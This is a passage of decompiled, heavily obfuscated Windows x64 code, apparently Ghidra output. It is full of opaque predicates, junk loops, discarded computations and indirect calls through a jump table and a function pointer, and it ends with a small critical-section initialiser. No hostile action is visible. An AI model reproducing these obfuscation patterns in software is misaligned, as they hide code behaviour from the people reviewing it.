                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            puVar35 = puVar36;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x72d9ab0d ^ 0x886e4e91) * -0x40d31800 >>
                 0x12 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
              lVar18 = (longlong)auStack_68 + lVar17 + 0x14eb;
              uVar42 = (uint)lVar18;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42 ^ 0xc5c04f5a;
              uVar27 = DAT_1400c3820 +
                       uVar27 + 0xd8d8d385 + (uVar27 ^ uVar27 + 0xd8d8d385) * -0x27272c7b;
              bVar25 = (byte)DAT_1400c3820 ^ (byte)lVar18;
              bVar48 = ((ulonglong)
                        ((uVar14 << (bVar25 & 0x1f) | uVar14 >> 0x20 - (bVar25 & 0x1f)) ^
                        (uVar42 << (bVar25 & 0x1f) | uVar42 >> 0x20 - (bVar25 & 0x1f))) * 0x202d8c7d
                       ) % 0xfff1 ==
                       ((ulonglong)
                        ((uVar14 ^ uVar42) << (bVar25 & 0x1f) |
                        (uVar14 ^ uVar42) >> 0x20 - (bVar25 & 0x1f)) * 0x202d8c7d) % 0xfff1;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x6be6b06b;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x6be6b06b;
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42) + 0x699d55f5 ^
                   0x1d7c2) * -0x5bee4800 >> 0x12 & 1) == 0) {
                bVar48 = bVar48 && (uVar14 * 0x2521b280 ^ uVar14 * -0x57b5bc9b >> 0xd) ==
                                   (uVar37 * 0x2521b280 ^ uVar37 * -0x57b5bc9b >> 0xd);
              }
              uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xc872f0c4U ^ 0x605e9dfa;
              uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xc872f0c4U ^ 0x605e9dfa;
              uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf8c6702;
              uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf8c6702;
              DAT_1400c3820 = uVar27;
              if (!(bool)((bVar48 | (uVar14 * 0x6369f800 | uVar14 * -0x57d392c1 >> 0x15) ==
                                    (uVar37 * 0x6369f800 | uVar37 * -0x57d392c1 >> 0x15) + 1) &
                         (bVar48 | uVar42 + 0xaac094fa +
                                   (uVar42 ^ uVar42 + 0xaac094fa) * -0x553f6b05 ==
                                   uVar38 + 0xaac094fa +
                                   (uVar38 ^ uVar38 + 0xaac094fa) * -0x553f6b05))) {
                *(undefined8 *)(puVar36 + -8) = 0x14008812b;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar36 + lVar18);
                *(undefined8 *)(puVar36 + lVar18 + -8) = 0x14008813b;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar36 + lVar19 + lVar18);
                *(undefined8 *)(puVar36 + lVar19 + lVar18 + -8) = 0x14008814b;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0xc339335b;
                uVar14 = (*puVar28 ^ 0x68c90158) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar36[lVar20 + lVar19 + lVar18] = 0x5b;
                puVar36[lVar20 + lVar19 + lVar18 + 1] = 0x2b;
                puVar36[lVar20 + lVar19 + lVar18 + 2] = 0x3b;
                puVar36[lVar20 + lVar19 + lVar18 + 3] = 0x78;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar36 + lVar20 + lVar19 + lVar18 + -8) = 0x1400881a5;
                lVar21 = FUN_1400a69b0();
                puVar35 = puVar36 + -lVar21 + lVar20 + lVar19 + lVar18;
                *(undefined8 *)(puVar36 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
              }
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x80eed01;
            DAT_1400bb7d0 = 0;
          }
          if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                (int)auStack_68 + 0x14eb + iVar13) + 0x7c42d461 ^ 0x1904469f) * 0x654692ff >> 0x19 &
              1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                (int)auStack_68 + 0x14eb + iVar13 ^ 0xcd0d1535) * 0x650fa580 >> 0x1b & 1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x6725441;
          puVar36 = puVar35;
          if (DAT_1400c3868 != (code *)0x0) {
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x15e26c99;
            uVar27 = uVar14 + 0x14b0abf5;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x14b0abf5 >> 0x14 & 1) != 0) {
              uVar41 = (longlong)auStack_68 + lVar17 + 0x14eb;
              uVar37 = (uint)uVar41;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0xd41b8f75;
              uVar42 = DAT_1400c3820 + (uVar14 * -0x28fbfe80 ^ uVar14 * 0x6bae0803 >> 0xd);
              uVar30 = (ulonglong)*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) * 0x25;
              uVar41 = (uVar41 & 0xffffffff) * 0x30;
              uVar45 = (ulonglong)DAT_1400c3820 * 0x3a;
              uVar29 = uVar30 + uVar41 + uVar45;
              auVar10._8_8_ = 0;
              auVar10._0_8_ = uVar29;
              uVar40 = uVar30 % 0x1fd + uVar41 % 0x1fd + uVar45 % 0x1fd;
              auVar11._8_8_ = 0;
              auVar11._0_8_ = uVar40;
              bVar48 = uVar29 % 0xfb == (uVar30 % 0xfb + uVar41 % 0xfb + uVar45 % 0xfb) % 0xfb &&
                       (((int)uVar29 + SUB164(auVar10 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
                        (int)uVar40 + SUB164(auVar11 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) &
                       0xffffU) == 0;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xe040960e;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xe040960e;
              uVar37 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar37 ^ 0x736a411f) *
                       -0xab2764f;
              if (((uVar37 >> 0x1e ^ uVar37 >> 10) & 1) == 0) {
                bVar48 = bVar48 && (uVar14 * 0x29bf8480 ^ uVar14 * -0x3bac80f7 >> 0xd) ==
                                   (uVar27 * 0x29bf8480 ^ uVar27 * -0x3bac80f7 >> 0xd);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x832ae10b;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x832ae10b;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb268022c;
              uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb268022c;
              DAT_1400c3820 = uVar42;
              if (!(bool)((bVar48 | uVar14 + 0x4033c8dd +
                                    (uVar14 ^ uVar14 + 0x4033c8dd) * 0x4033c8dd ==
                                    uVar27 + 0x4033c8de +
                                    (uVar27 ^ uVar27 + 0x4033c8dd) * 0x4033c8dd) &
                         (bVar48 | (uVar37 * -0x4e38d580 ^ uVar37 * 0xf638e55 >> 0xd) ==
                                   (uVar38 * -0x4e38d580 ^ uVar38 * 0xf638e55 >> 0xd)))) {
                *(undefined8 *)(puVar35 + -8) = 0x1400885d2;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar35 + lVar18);
                *(undefined8 *)(puVar35 + lVar18 + -8) = 0x1400885e2;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x1400885f2;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0x3357d02d;
                uVar14 = (*puVar28 ^ 0xc6870a8) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar35[lVar20 + lVar19 + lVar18] = 0x66;
                puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x30;
                puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x17;
                puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x6f;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x14008864c;
                lVar21 = FUN_1400a69b0();
                puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
              }
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xca1aa3a;
            uVar27 = uVar14 + 0xa2e46344;
            if ((uVar27 + (uVar14 ^ uVar27) * -0x5d1b9cbb >> 0x10 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x49eba6d9
            ;
            *(undefined8 *)(puVar36 + -0x28) = 0x14008874c;
            (*DAT_1400c3868)();
          }
          if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                (int)auStack_68 + 0x14eb + iVar13) + 0x5eeac88 ^ 0xa19dcae5) * -0x64cc9800 >> 0x15 &
              1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xef626071;
          uVar27 = uVar14 + 0x967bbeda;
          if ((uVar27 + (uVar14 ^ uVar27) * -0x69844125 >> 0x1a & 1) != 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
            } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x7377fd8d;
          uVar37 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x6d061047) -
                   (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x6d061047);
          uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                    (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x4b62e163)) + 0x4b62e16aU &
                   7) + uVar37 ^ uVar37;
          uVar14 = uVar27 + uVar37;
          if (uVar37 == 0) {
            uVar14 = uVar27;
          }
          UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8450)[(int)uVar14];
          *(undefined8 *)(puVar36 + -0x28) = 0x1400888f4;
          (*UNRECOVERED_JUMPTABLE_00)();
          goto LAB_1400888f8;
        }
      }
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1428) =
           ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
            0x3a8b5462) * 0x30d6a480 >> 0x1d & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1428) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1424) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1424) & 1) != 0);
      }
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1420) =
           ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
            0xa962f784) * 0x69cdd580 >> 0x13 & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1420) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x141c) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x141c) & 1) != 0);
      }
      *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + -0x2ecc55ef;
      goto LAB_1400888f8;
    }
  }
  uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
           0x34754a3a;
  uVar27 = uVar14 + 0x8a203128;
  *(bool *)((longlong)auStack_68 + lVar17 + 0x14b0) =
       (uVar27 + (uVar14 ^ uVar27) * -0x75dfced7 >> 0x18 & 1) == 0;
  if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14b0) & 1) == 0) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
      *(bool *)((longlong)auStack_68 + lVar17 + 0x14ac) =
           uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
    } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14ac) & 1) != 0);
  }
  *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x20eb8bd7;
LAB_1400888f8:
  if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13) +
        0x35ac823b ^ 0x6206af2e) * 0x57aa2d15 >> 0x1c & 1) != 0) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
  }
  *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + -0x47649a5b;
  return;
}

/* ---- FUN_1400889c0 @ 0x1400889c0 ---- */
undefined4 FUN_1400889c0(void)

{
  BOOL BVar1;
  undefined4 local_4;
  
  if ((DAT_1400bb7e0 & 1) == 0) {
    BVar1 = InitializeCriticalSectionEx((LPCRITICAL_SECTION)&DAT_1400bb7e8,0,0);
    if (BVar1 == 0) {
      local_4 = 0;
    }
    else {
      DAT_1400bb7e0 = 1;
      local_4 = 1;
    }
  }
  else {
    local_4 = 1;
  }
  return local_4;
}

